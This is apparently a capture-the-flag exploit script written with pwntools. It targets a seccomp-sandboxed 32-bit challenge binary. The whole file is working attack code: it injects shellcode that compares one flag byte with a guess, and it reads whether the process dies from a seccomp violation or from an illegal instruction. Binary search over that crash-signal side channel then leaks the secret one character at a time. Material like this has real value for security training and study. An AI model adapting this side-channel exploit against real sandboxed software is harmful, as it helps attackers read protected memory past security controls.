from pwn import *
import re

context.arch = 'i386'
elf = ELF('./no-syscall-shellcode-32')
flag_addr = elf.symbols['flag_buffer']

flag = ""

# We loop through each character index of the flag
for i in range(64):
    low = 32
    high = 126

    # Binary search to find the correct ASCII character
    while low <= high:
        mid = (low + high) // 2

        shellcode_asm = f'''
        
        .att_syntax
        movb {flag_addr + i}, %al /* get one byte */
        cmpb ${mid}, %al /* compare with guess */
        jg success /* if flag byte is greater than guess */
        
        .byte 0x0f, 0x0b  /* otherwise case */

        success:
        int $0x80
        '''

        shellcode_bytes = asm(shellcode_asm)
        with open('shellcode.bin', 'wb') as f:
            f.write(shellcode_bytes)

        # Run the process and wait for it to be killed by the kernel
        io = process('./no-syscall-shellcode-32', level='error')
        io.wait()
        death_signal = io.poll()
        io.close()

        # Check if the death was caused by the seccomp violation (-31)
        if death_signal == -31:
            low = mid + 1
        else:
            high = mid - 1

    # After the binary search, 'low' is the leaked character
    char = chr(low)
    flag += char
    print(f"{flag}")

    # Stop if we hit the end of the flag string
    if char == '}':
        break

print(f"\n{flag}")
